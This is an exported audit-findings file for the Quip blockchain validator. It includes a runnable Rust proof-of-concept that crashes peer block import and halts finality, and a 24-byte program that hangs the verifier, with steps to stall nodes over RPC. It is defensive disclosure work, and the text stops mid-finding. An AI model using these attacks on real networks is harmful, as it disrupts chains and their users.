# Grego audit, October 2026: Findings that apply to `quip-validator`

Source: GregoAI scan exports for wp-1 (qblock proof of useful work and the compute mempool), scanned 2026-11-09, wp-2 (pqhybridsign integration), scanned 2026-11-11, wp-3 (Quip pallets and runtime construction), scanned 2026-11-09. The scan reports in this folder are `repo-wp-1-scan-nov-9-report.pdf`, `repo-wp-2-scan-nov-11-report.pdf`, `repo-wp-3-scan-nov-9-report.pdf`. The scope is the *External Audit Scope for Grego: Quip Chain*, with the frozen commits on `audit-october-2026` in each repository.

This file reproduces the exported findings text for the 26 of 26 findings that apply to `quip-validator`. The text keeps the wording of the export. Only the headings are shifted down two levels to fit this file. The scan reports are the authoritative copy.

Finding identifiers: W1, W2, and W3 name the scan (wp-1, wp-2, wp-3), and the number is the position of the finding in that scan. Commit messages name the wp-2 findings G-001 to G-003. W2-001 is G-001, W2-002 is G-002, and W2-003 is G-003.

## Applicable findings

| ID | Title | Severity | Why it applies to this repository |
|---|---|---|---|
| [W1-001](#w1-001) | store_program Preverifies Unbounded Stack Depth Before Deposit | High | Target is `store_program` in `pallet-xqvm`, which runs the xqvm verifier before it takes a deposit. |
| [W1-002](#w1-002) | pallet xqvm execute Exhausts Shared Wasm Allocator | High | Target is `execute` in `pallet-xqvm` and the shared Wasm allocator of the runtime. |
| [W1-003](#w1-003) | xqvmverifierverify Nonterminates Due To Faulty Register Meet | High | The fault is in the `xqvm` library from `xquad`. The validator runs it in `store_program` of `pallet-xqvm`, so the fix arrives here as a dependency pin. |
| [W1-004](#w1-004) | Duplicate Rows Satisfy `min_solutions` | Medium | Targets are proof validation in `pallet-quantum-pow` and solution counting in the compute mempool pallet. |
| [W1-005](#w1-005) | A miner can keep PoW difficulty artifically low by hiding its best answers | Medium | Target is the difficulty controller in `pallet-quantum-pow`. |
| [W1-006](#w1-006) | A proposer can keep the solver's solution and lock the reward away forever | Medium | Target is reward settlement in the compute mempool pallet. |
| [W1-007](#w1-007) | QuantumPow submit_proof Weight Expression Eagerly Decodes Topology | Medium | Target is the `submit_proof` weight expression in `pallet-quantum-pow`. |
| [W1-008](#w1-008) | Running a chain program does unpriced CPU work and writes permanent data that its fee never covers | Medium | Target is the pricing of `execute` in `pallet-xqvm`. |
| [W1-009](#w1-009) | Miner registry query reads every permanent row before paging, letting anyone stall RPC nodes | Medium | Target is the `participants_by_qblock` runtime API of `pallet-miner-registry`. |
| [W1-010](#w1-010) | Compute mempool submission weight is benchmarked only on a cache-friendly graph layout | Low | Target is the `submit_solution` benchmark of the compute mempool pallet and `quantum-validation`. |
| [W1-011](#w1-011) | Instruction Next Lexical Pairing Closes Wrong Frame | Low | The fault is in the `xqvm` library from `xquad`. The validator runs it in `store_program` of `pallet-xqvm`, so the fix arrives here as a dependency pin. |
| [W1-012](#w1-012) | Zero-Work Answers Take Rewards On Orders Without An Energy Cap | Low | Target is the ranking in the compute mempool pallet. |
| [W1-013](#w1-013) | Vm exec_energy clones sample before allocation charge | Low | The fault is in the `ENERGY` instruction of `xqvm`. The VM memory budget of `pallet-xqvm` is set in this repository. |
| [W1-014](#w1-014) | XQVM verifier counts writes in dead code as real | Low | The fault is in the `xqvm` library from `xquad`. The validator runs it in `store_program` of `pallet-xqvm`, so the fix arrives here as a dependency pin. |
| [W2-001](#w2-001) | insert-hybrid-key Leaks the Validator Mnemonic | Low | Target is the `insert-hybrid-key` command of the node. |
| [W2-002](#w2-002) | Hybrid keys accept an empty sr25519 half, so a signature passes with only its FN-DSA half real | Low | Targets are the genesis session keys of the runtime and the envelope verification in `transaction-crypto-core`. The fork and `pqhybridsign` hold the key checks. |
| [W2-003](#w2-003) | H4 keys created with a `//` derivation path lose their post-quantum protection | Low | Target is key derivation in the fork and in `pqhybridsign`. The node and the signers in this repository use that derivation, so the fix arrives here as dependency pins and regenerated fixtures. |
| [W3-001](#w3-001) | Anyone can copy another solver's answer and take its compute mempool reward | Critical | Target is solution submission and ranking in the compute mempool pallet. |
| [W3-002](#w3-002) | A genesis validator can backdate block 1 to 1970 and make a new chain mint 57 years of QUIP at launch | Critical | Targets are the emission controller pallet and the staking payout configuration. |
| [W3-003](#w3-003) | A small self-nested permissionless call makes a node compute indefinitely, freezing all transaction services | High | Target is `dispatch_as_root` in `pallet-validator-admission` and its runtime call type. |
| [W3-004](#w3-004) | Unauthenticated Contract Dry-Run Freezes a Node Until Restart | High | Target is the `pallet-revive` dry run that the runtime exposes. The fix is in the fork and arrives here as a fork pin. |
| [W3-005](#w3-005) | Block space costs 1 planck per byte, so anyone can fill every block for almost free | High | Target is `LengthToFee` in the runtime configuration. |
| [W3-006](#w3-006) | Unpriced 640 KB job orders are stored forever, bloating chain state and freezing mempool settlement | Medium | Target is job order storage in the compute mempool pallet. |
| [W3-007](#w3-007) | Restarting the chain from a fresh genesis lets anyone replay every user's old Ethereum transactions | Medium | Target is the EVM chain id of the genesis presets and `pallet-evm-chain-id`. |
| [W3-008](#w3-008) | Underpriced XQVM opcode `GETLINE` makes blocks overrun the slot deadline and drop slots | Medium | The fault is in the step price of `xqvm`. The block weights and the VM budget are set in this repository, and the fix arrives here as a dependency pin. |
| [W3-009](#w3-009) | A miner can submit one proof 8 times to block a better proof and take its qblock reward | Low | Target is proof submission in `pallet-quantum-pow` and the 8-proof limit in the runtime configuration. |

## Findings that do not apply

Every finding applies to this repository.

## Detailed findings

<a id="w1-001"></a>

### W1-001: store_program Preverifies Unbounded Stack Depth Before Deposit

| Field | Value |
|---|---|
| Severity | High |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `001-store-program-preverifies-unbounded-stack-depth-before-depos.md` |

The export holds no description for this finding. The body is the single word "WIP", and the file has no file, function, or line reference.

<a id="w1-002"></a>

### W1-002: pallet xqvm execute Exhausts Shared Wasm Allocator

| Field | Value |
|---|---|
| Severity | High |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `002-pallet-xqvm-execute-exhausts-shared-wasm-allocator.md` |

**Report heading.** Five ordinary transactions create a block only its author can import, halting finality

#### Summary

Each XQVM run may use 16 MiB of memory, but nothing limits the total across a block. The block author runs every transaction in its own fresh memory, while every other node runs the whole block in one shared memory, so five ordinary transactions fit for the author and crash everyone else. The author keeps the block, every other validator rejects it, and the network splits into single-validator forks with finality halted until operators intervene.

#### Description

Any signed account can store an XQVM program and run it with `execute`. Each call creates a new VM with its own 16 MiB memory budget ([lib.rs#L644-679](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L644-679)). Nothing in the pallet or the runtime counts VM memory across the calls in a block.

The runtime sizes that budget as one eighth of the executor's 128 MiB heap, a heap its own comment calls "shared by everything the block does" ([mod.rs#L528-547](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L528-547)). The only check on it is a test that compares one call's budget with the whole heap ([mod.rs#L908-924](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L908-924)).

The budget counts the bytes a program asks for, not the memory the heap hands out. `BSMX`, the opcode that creates a sample, charges 8 bytes per sample element and then allocates exactly that many ([vm.rs#L1980-1989](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L1980-1989)). The executor's heap allocator rounds every request up to the next power of two ([freeing\_bump.rs#L155](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/allocator/src/freeing_bump.rs#L155)), so a request just above a power of two occupies almost twice its charge.

Freed memory is only reused for a request of exactly the same rounded size. Any other request takes new space, which is never given back ([freeing\_bump.rs#L438-L441](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/allocator/src/freeing_bump.rs#L438-L441)). Calls that use different sizes therefore pile up in the heap instead of reusing it.

The author and every other node run a block differently. The author builds it with one runtime call per transaction ([block-builder/src/lib.rs#L299-L311](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/block-builder/src/lib.rs#L299-L311)), and every runtime call starts with a fresh heap ([runtime.rs#L171-L176](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/executor/wasmtime/src/runtime.rs#L171-L176)). It then imports its own block from the stored results without running it again ([babe/src/lib.rs#L849](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/consensus/babe/src/lib.rs#L849), [client.rs#L844](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/service/src/client/client.rs#L844)).

Every other node runs the whole block in a single runtime call, so all its transactions share one heap ([client.rs#L847-L860](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/service/src/client/client.rs#L847-L860)). When that heap runs out, the host allocation panics and the whole block run traps ([io/src/lib.rs#L1820-L1821](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/io/src/lib.rs#L1820-L1821)). The node then rejects the entire block, not just one transaction.

An attacker stores one 1,040-byte program that reads a size from its input and allocates 255 samples of that size. They then send five `execute` calls with sizes 8,193, 16,385, 32,769, 65,537 and 1,048,577, each just above a power of two. Calls two to five stop at their 16 MiB budget, but a failed call is still included in the block, and what it allocated still counts.

Measured against the runtime built from quip-validator commit `962ea17`, whose heap holds just over 128 MiB (134.3 MB):

|                 | Author (fresh heap per transaction)           | Every other node (one heap for the block) |
| ---------------- | --------------------------------------------- | ----------------------------------------- |
| First four calls | 33.5, 33.3, 33.1 and 32.5 MB, each on its own | 132.3 MB together                         |
| Fifth call       | 16.8 MB on its own                            | does not fit, so the block traps          |

The author keeps the block, and every other node rejects it. A failed import leaves those nodes unchanged, so the five transactions stay valid in their pools and keep spreading.

Each validator that authors next includes them too and ends up alone on its own fork. No block after the attack is accepted by more than one validator, so finality stops.

The attack costs about 0.38 QUIP in fees plus a refundable 0.21 QUIP program deposit. It can be repeated after any recovery.

The live Aglais testnet runs this code with the default heap. It reports spec 119 and node build `bc4552a`, whose `execute` and 16 MiB budget are the same as at commit `962ea17`. The latest `main` (`1549829`) moves the pallet to xqvm 0.5.1, which charges memory the same way ([vm.rs#L1992-2001](https://gitlab.com/quip.network/xquad/-/blob/98bbf276ff0030d3c08b5e000d28ba67c17163e2/xqvm/src/vm.rs#L1992-2001)).

#### Impact (High)

Any account with less than 1 QUIP can split the validator set into single-validator forks and halt finality for the whole network. The halt lasts until validators coordinate an off-chain fix, because no block after the attack can be finalized.

#### Mitigation

- Bound VM memory per block, not only per call: keep a block-scoped counter in `pallet_xqvm::execute` that charges each call the memory it can really occupy (every allocation rounded up to a power of two) and fails the call once the block's total would pass a cap below the heap. Keep the counter in the dispatch path so calls inside `Utility` batches count, and leave room under the cap for the block's own bytes, which importing nodes hold in the same heap.
- Apply the same counter to the compute mempool's VM runs ([xqvm.rs#L127-131](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/xqvm.rs#L127-131)), which get the same 16 MiB budget inside the same heap.
- As a safeguard on the node, have the author execute its finished block in a single runtime call, as importers do, before announcing it.

#### Proof of Concept

Save the test below as `runtime/tests/shared_heap_poc.rs` in [quip-validator](https://gitlab.com/quip.network/quip-validator) at commit `962ea17`. It runs the compiled runtime through `sc_executor::WasmExecutor`, the executor the node uses, with its default heap. Building the attack block the way an author does, one runtime call per transaction, applies and includes all five `execute` calls from an ordinary account. Importing the same block the way every other node does, in one `Core_execute_block` call, traps with `Failed to allocate memory: "Allocator ran out of space"`, while the same block without the fifth call imports normally and the five transactions stay valid for the pool.

```rust
//! Five ordinary `Xqvm::execute` transactions build a block that only its
//! author can import.
//!
//! The test runs the compiled Wasm runtime through `sc_executor::WasmExecutor`,
//! the executor the node uses, with the node's default heap. It makes the
//! node's own runtime calls in the node's own order:
//!
//! * the author builds a block with `Core_initialize_block`, one
//!   `BlockBuilder_apply_extrinsic` per transaction and
//!   `BlockBuilder_finalize_block`, each a separate call with a fresh heap;
//! * every other node imports it with one `Core_execute_block` call, so the
//!   whole block shares one heap.

use codec::{Decode, Encode};
use quip_protocol_runtime::{
    native_tx_extension, Address, Block, Header, Nonce, Runtime, RuntimeCall, RuntimeGenesisConfig,
    Signature, SignedPayload, TxExtension, UncheckedExtrinsic, SLOT_DURATION, UNIT, WASM_BINARY,
};
use quip_transaction_crypto::{account_id_from_public, HybridPair, HybridTxSignature};
use sc_executor::WasmExecutor;
use sc_executor_common::runtime_blob::RuntimeBlob;
use sp_consensus_babe::{
    digests::{PreDigest, SecondaryPlainPreDigest},
    Slot, BABE_ENGINE_ID,
};
use sp_core::{
    traits::{CallContext, CodeExecutor, RuntimeCode, WrappedRuntimeCode},
    Pair as _, H256,
};
use sp_io::{SubstrateHostFunctions, TestExternalities};
use sp_runtime::{
    generic,
    traits::{BlakeTwo256, Hash as _, Header as _},
    transaction_validity::{TransactionSource, TransactionValidity},
    ApplyExtrinsicResult, BuildStorage, Digest, DigestItem, DispatchError, Storage,
};

type Executor = WasmExecutor<SubstrateHostFunctions>;

/// One runtime API call, made the way the node makes it.
fn try_call(
    executor: &Executor,
    state: &mut TestExternalities,
    method: &str,
    data: &[u8],
    context: CallContext,
) -> Result<Vec<u8>, String> {
    let wasm = WASM_BINARY.expect("this test needs the Wasm runtime build");
    let fetcher = WrappedRuntimeCode(wasm.into());
    let code = RuntimeCode {
        code_fetcher: &fetcher,
        heap_pages: None, // no `:heappages` override, as on the chain
        hash: sp_core::blake2_256(wasm).to_vec(),
    };
    let (result, native) = executor.call(&mut state.ext(), &code, method, data, context);
    assert!(!native, "{method} must run in Wasm");
    result.map_err(|error| error.to_string())
}

fn call(executor: &Executor, state: &mut TestExternalities, method: &str, data: &[u8]) -> Vec<u8> {
    try_call(executor, state, method, data, CallContext::Onchain)
        .unwrap_or_else(|error| panic!("{method} failed: {error}"))
}

/// The same call with the same default heap, also returning how much of the
/// heap it used as the executor's own allocator reports it (its high-water mark).
fn call_measured(
    executor: &Executor,
    state: &mut TestExternalities,
    method: &str,
    data: &[u8],
) -> (Result<Vec<u8>, String>, u32) {
    let wasm = WASM_BINARY.expect("this test needs the Wasm runtime build");
    let blob = RuntimeBlob::uncompress_if_needed(wasm).expect("runtime blob");
    let (result, stats) =
        executor.uncached_call_with_allocation_stats(blob, &mut state.ext(), false, method, data);
    let used = stats
        .map(|stats| stats.address_space_used)
        .unwrap_or_default();
    (result.map_err(|error| error.to_string()), used)
}

fn megabytes(bytes: u32) -> f64 {
    f64::from(bytes) / 1_000_000.0
}

fn quip(planck: u128) -> f64 {
    planck as f64 / UNIT as f64
}

/// `PUSH1 0; INPUT r0; (LOAD r0; BSMX r_i) for i in 1..=255; HALT`: read one
/// size from calldata and allocate 255 samples of that size. Wrapped in the
/// XQBC v1 container (magic, version, two slot bytes, big-endian code length
/// and CRC-32, code), 1,040 bytes in total.
fn program() -> Vec<u8> {
    const LOAD: u8 = 0x0A;
    const INPUT: u8 = 0x0E;
    const PUSH1: u8 = 0x11;
    const BSMX: u8 = 0x43;
    const HALT: u8 = 0xFF;
    let mut code = vec![PUSH1, 0, INPUT, 0];
    for register in 1..=255u8 {
        code.extend([LOAD, 0, BSMX, register]);
    }
    code.push(HALT);

    let crc = code.iter().fold(!0u32, |mut crc, &byte| {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            crc = if crc & 1 == 1 {
                (crc >> 1) ^ 0xEDB8_8320
            } else {
                crc >> 1
            };
        }
        crc
    });
    let mut container = b"XQBC".to_vec();
    container.extend([1, 0, 0]);
    container.extend((code.len() as u32).to_be_bytes());
    container.extend((!crc).to_be_bytes());
    container.extend(code);
    container
}

#[test]
#[allow(non_snake_case)]
fn test_POC_ExecuteCallsMakeBlockOnlyAuthorCanImport() {
    let executor = Executor::builder().build();

    // Setup: one ordinary account holding 10 QUIP. No role, no privilege.
    const FUNDS: u128 = 10 * UNIT;
    let attacker = HybridPair::from_seed_slice(&[0xA7; 32]).expect("valid seed");
    let attacker_id = account_id_from_public(&attacker.public());
    let genesis: Storage = RuntimeGenesisConfig {
        balances: pallet_balances::GenesisConfig {
            balances: vec![(attacker_id.clone(), FUNDS)],
            ..Default::default()
        },
        ..Default::default()
    }
    .build_storage()
    .expect("genesis builds");
    let genesis_hash = TestExternalities::new(genesis.clone())
        .execute_with(|| frame_system::BlockHash::<Runtime>::get(0));
    let balance = |state: &mut TestExternalities| {
        state.execute_with(|| frame_system::Account::<Runtime>::get(&attacker_id).data)
    };

    // Sign the way a wallet does: immortal era, no tip.
    let sign = |call: RuntimeCall, nonce: Nonce| -> UncheckedExtrinsic {
        TestExternalities::new(genesis.clone()).execute_with(|| {
            let tx_extension = native_tx_extension(generic::Era::Immortal, nonce, 0);
            let payload =
                SignedPayload::new(call.clone(), tx_extension.clone()).expect("payload builds");
            let signature =
                payload.using_encoded(|bytes| HybridTxSignature::sign(&attacker, bytes));
            generic::UncheckedExtrinsic::new_signed(
                call,
                Address::Id(attacker_id.clone()),
                signature,
                tx_extension,
            )
            .into()
        })
    };

    // A BABE author's header: a slot pre-digest, then the timestamp inherent.
    let header_for = |number: u32, parent: H256, slot: u64| -> Header {
        let pre_digest = PreDigest::SecondaryPlain(SecondaryPlainPreDigest {
            authority_index: 0,
            slot: Slot::from(slot),
        });
        Header::new(
            number,
            H256::zero(),
            H256::zero(),
            parent,
            Digest {
                logs: vec![DigestItem::PreRuntime(BABE_ENGINE_ID, pre_digest.encode())],
            },
        )
    };
    let timestamp = |slot: u64| -> UncheckedExtrinsic {
        generic::UncheckedExtrinsic::<Address, RuntimeCall, Signature, TxExtension>::new_bare(
            pallet_timestamp::Call::<Runtime>::set {
                now: SLOT_DURATION * slot,
            }
            .into(),
        )
        .into()
    };

    // The author: one runtime call per step, so every transaction gets a fresh
    // heap. Returns each transaction's result and, when `measure` is set, the
    // heap its call used.
    let author = |state: &mut TestExternalities,
                  header: Header,
                  xts: &[UncheckedExtrinsic],
                  measure: bool| {
        call(&executor, state, "Core_initialize_block", &header.encode());
        let applied: Vec<(ApplyExtrinsicResult, u32)> = xts
            .iter()
            .map(|xt| {
                let (out, heap) = if measure {
                    call_measured(
                        &executor,
                        state,
                        "BlockBuilder_apply_extrinsic",
                        &xt.encode(),
                    )
                } else {
                    let out = call(
                        &executor,
                        state,
                        "BlockBuilder_apply_extrinsic",
                        &xt.encode(),
                    );
                    (Ok(out), 0)
                };
                let out = out.expect("the author's call does not trap");
                (
                    ApplyExtrinsicResult::decode(&mut &out[..]).expect("decodes"),
                    heap,
                )
            })
            .collect();
        let out = call(&executor, state, "BlockBuilder_finalize_block", &[]);
        let header = Header::decode(&mut &out[..]).expect("decodes");
        (
            Block {
                header,
                extrinsics: xts.to_vec(),
            },
            applied,
        )
    };

    // Block 1: the attacker stores the 1,040-byte program; the verifier accepts it.
    let bytecode = program();
    assert_eq!(bytecode.len(), 1_040);
    let program_hash = BlakeTwo256::hash(&bytecode);
    let store = sign(
        pallet_xqvm::Call::<Runtime>::store_program {
            bytecode: bytecode.try_into().unwrap(),
        }
        .into(),
        0,
    );
    let (block1, applied) = author(
        &mut TestExternalities::new(genesis.clone()),
        header_for(1, genesis_hash, 1),
        &[timestamp(1), store],
        false,
    );
    assert!(
        applied.iter().all(|(result, _)| *result == Ok(Ok(()))),
        "{applied:?}"
    );

    // Every node imports block 1 normally. Its state is the parent of the attack block.
    let parent = || {
        let mut state = TestExternalities::new(genesis.clone());
        let block = block1.encode();
        try_call(
            &executor,
            &mut state,
            "Core_execute_block",
            &block,
            CallContext::Onchain,
        )
        .expect("block 1 imports");
        state
    };
    let mut after_block1 = parent();
    assert!(
        after_block1.execute_with(|| pallet_xqvm::Programs::<Runtime>::contains_key(program_hash))
    );
    let before = balance(&mut after_block1);

    // Block 2: five `execute` calls, each reading one sample size from calldata.
    // Each size sits just above a power of two, so the heap's size classes
    // nearly double it, and each call uses a different size class.
    let sizes = [8_193i64, 16_385, 32_769, 65_537, 1_048_577];
    let executes: Vec<UncheckedExtrinsic> = sizes
        .iter()
        .zip(1..)
        .map(|(&size, nonce)| {
            let call = pallet_xqvm::Call::<Runtime>::execute {
                program_hash,
                calldata: vec![size].try_into().unwrap(),
                output_slots: 0,
                step_limit: 2_100_000,
            };
            sign(call.into(), nonce)
        })
        .collect();
    let mut xts = vec![timestamp(2)];
    xts.extend(executes.iter().cloned());
    let parent_hash = block1.header.hash();

    // 1. The author builds block 2. Each call runs alone in a fresh heap and
    //    fits; calls 2-5 stop at the per-call 16 MiB budget, which is a normal
    //    dispatch error, so all five are included and all five pay fees.
    let mut author_state = parent();
    let (block2, applied) = author(&mut author_state, header_for(2, parent_hash, 2), &xts, true);
    assert_eq!(block2.extrinsics.len(), 6);
    let budget_hit: DispatchError = pallet_xqvm::Error::<Runtime>::VmMemoryLimitExceeded.into();
    assert_eq!(applied[1].0, Ok(Ok(())));
    for (result, _) in &applied[2..] {
        assert_eq!(*result, Ok(Err(budget_hit)));
    }
    let after = balance(&mut author_state);
    let fees = before.free - after.free;

    // 2. Every other node imports block 2 in one call. The calls share one
    //    heap, it runs out during the fifth call, and the whole block traps.
    let (imported, peer_heap) = call_measured(
        &executor,
        &mut parent(),
        "Core_execute_block",
        &block2.encode(),
    );
    let error = imported.expect_err("peers must not import block 2");
    assert!(error.contains("Failed to allocate memory"), "{error}");

    // Control: the same block without the fifth call imports normally, so the
    //    trap comes from memory adding up across calls, not from one call.
    let (control, _) = author(
        &mut parent(),
        header_for(2, parent_hash, 2),
        &xts[..5],
        false,
    );
    let (imported, control_heap) = call_measured(
        &executor,
        &mut parent(),
        "Core_execute_block",
        &control.encode(),
    );
    imported.expect("four calls import");

    // 3. A failed import changes nothing, so on every other node the five
    //    transactions are still valid and still gossiped. Their next author
    //    puts them in its own block 2, which only that author can import.
    for xt in &executes {
        let data = (TransactionSource::External, xt, parent_hash).encode();
        let out = try_call(
            &executor,
            &mut parent(),
            "TaggedTransactionQueue_validate_transaction",
            &data,
            CallContext::Offchain,
        )
        .expect("validation runs");
        let validity = TransactionValidity::decode(&mut &out[..]).expect("decodes");
        assert!(validity.expect("still valid").propagate);
    }

    println!("author, block 2 (one fresh heap per transaction):");
    for ((result, heap), size) in applied[1..].iter().zip(sizes) {
        println!(
            "  execute(size {size:>9}): {:>5.1} MB of heap, {result:?}",
            megabytes(*heap)
        );
    }
    println!(
        "peer, block 2 (one heap): {:.1} MB in use, then: {}",
        megabytes(peer_heap),
        error.lines().next().unwrap_or_default()
    );
    println!(
        "peer, same block without the fifth call: imported, {:.1} MB of heap",
        megabytes(control_heap)
    );
    println!("all five transactions are still valid in the peer's pool");
    println!(
        "attacker cost: {:.4} QUIP in fees for block 2, {:.4} QUIP program deposit held",
        quip(fees),
        quip(before.reserved)
    );
}
```

Run it from the repository root. The Wasm runtime is built with Rust 1.95.0, because with Rust 1.96 it fails to link (`undefined symbol: ext_misc_print_utf8_version_1`). The test takes under a minute once built:

```bash
rustup toolchain install 1.95.0 --target wasm32v1-none --component rust-src
WASM_BUILD_TOOLCHAIN=1.95.0 cargo test -p quip-protocol-runtime --test shared_heap_poc -- --nocapture
```

Output:

```text
author, block 2 (one fresh heap per transaction):
  execute(size      8193):  33.5 MB of heap, Ok(Ok(()))
  execute(size     16385):  33.3 MB of heap, Ok(Err(Module(ModuleError { index: 8, error: [19, 0, 0, 0], message: None })))
  execute(size     32769):  33.1 MB of heap, Ok(Err(Module(ModuleError { index: 8, error: [19, 0, 0, 0], message: None })))
  execute(size     65537):  32.5 MB of heap, Ok(Err(Module(ModuleError { index: 8, error: [19, 0, 0, 0], message: None })))
  execute(size   1048577):  16.8 MB of heap, Ok(Err(Module(ModuleError { index: 8, error: [19, 0, 0, 0], message: None })))
peer, block 2 (one heap): 132.3 MB in use, then: Execution aborted due to trap: host code panicked while being called by the runtime: Failed to allocate memory: "Allocator ran out of space"
peer, same block without the fifth call: imported, 132.3 MB of heap
all five transactions are still valid in the peer's pool
attacker cost: 0.3842 QUIP in fees for block 2, 0.2104 QUIP program deposit held
test test_POC_ExecuteCallsMakeBlockOnlyAuthorCanImport ... ok

test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 46.86s
```

<a id="w1-003"></a>

### W1-003: xqvmverifierverify Nonterminates Due To Faulty Register Meet

| Field | Value |
|---|---|
| Severity | High |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `003-xqvmverifierverify-nonterminates-due-to-faulty-register-meet.md` |

**Report heading.** Uploading a 24-byte XQVM program halts block production

#### Summary

Any account can upload a small XQVM program whose verification never finishes. Verification runs while a validator is building a block, so that block is never finished, the upload stays valid in every node's queue, and each following validator gets stuck on it the same way. One transaction, which the attacker is never charged for, stops block production and finality for the whole chain.

#### Description

`store_program` accepts bytecode from any signed account and runs `xqvm::verifier::verify` on it before it holds a deposit or writes storage ([lib.rs#L518-529](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L518-529)). The verifier therefore runs inside the extrinsic, while a validator is building a block.

The verifier first runs a register type analysis ([phase.rs#L165-L170](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/verifier/phase.rs#L165-L170)). A worklist loop re-processes the successors of every block whose state changed, and it has no step limit ([solver.rs#L118-L146](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/solver.rs#L118-L146)). The loop only stops if merging incoming states always moves values in one direction.

The merge rule breaks that ([register.rs#L122-L138](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L122-L138)):

```rust
match (a, b) {
    (T::Any, x) | (x, T::Any) => x,
    (x, y) if x == y => x,
    // ... two rows for related concrete types ...
    (T::Unset, _) | (_, T::Unset) => T::Any,
    _ => T::Conflict,
}
```

`Any` is the starting value that means "no information yet". It is also what `Unset` merged with any concrete type returns. So `Unset` merged with `Int` gives `Any`, but `Unset` merged with `Any` gives `Unset`.

Adding information can therefore move a block's state back up. Inside a loop, the states of the blocks can keep flipping forever.

The 24-byte program `JUMPI1 .1; STOW r0; TARGET; TARGET; TARGET; JUMPI1 .0` does exactly this. Its loop has two entry points, and only one of them writes `r0`. The only gate in front of the verifier counts 6 blocks and loop depth 0, far below the limits of 2,048 and 32.

Filtering one payload does not help. A 32-byte variant passes every other verifier check, and programs of about 530 bytes that write all 256 registers in a loop reach the all-`Any` state that `transfer` treats as dead code ([register.rs#L171-L173](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L171-L173)). The decoder also ignores header bytes 5 and 6 ([program.rs#L201](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/bytecode/program.rs#L201)), so every program has 65,536 encodings with different hashes.

The transaction pool checks the transaction without dispatching the call ([executive/src/lib.rs#L955-L996](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/executive/src/lib.rs#L955-L996)). The upload is accepted, gossiped and never expires. The block builder then runs it synchronously and commits nothing until the call returns ([block-builder/src/lib.rs#L294-L319](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/block-builder/src/lib.rs#L294-L319)).

The call never returns, so the slot worker eventually gives up on the proposal ([slots/src/lib.rs#L207-L222](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/consensus/slots/src/lib.rs#L207-L222)). That window is never longer than 516 seconds: 4 s of each 6 s slot plus a backoff capped at 512 s ([slots/src/lib.rs#L642-L668](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/consensus/slots/src/lib.rs#L642-L668), [service.rs#L320](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/node/src/service.rs#L320)). The block is never sealed, so the fee and nonce changes are thrown away and the same transaction waits for the next author.

Every author that picks it up hangs the same way, so no block is produced and GRANDPA finality stops. Each abandoned attempt also keeps one WebAssembly instance busy for good, and a node allows only 64 ([runtime.rs#L121-L131](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/executor/wasmtime/src/runtime.rs#L121-L131)).

The same signed bytes also work against any node through the `state_call` RPC with `BlockBuilder_apply_extrinsic` ([state/mod.rs#L38-L39](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/rpc-api/src/state/mod.rs#L38-L39)). That route needs no author and never touches the pool. Block import uses the same 64 instances, so 64 such requests stop block import and every other runtime call on that node.

Both runtime crates include the pallet at index 8 ([lib.rs#L1695-1696](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/lib.rs#L1695-1696)). The compute mempool links `xqvm` 0.5.0, whose register and solver code is identical, as it is in 0.5.1.

#### Impact (High)

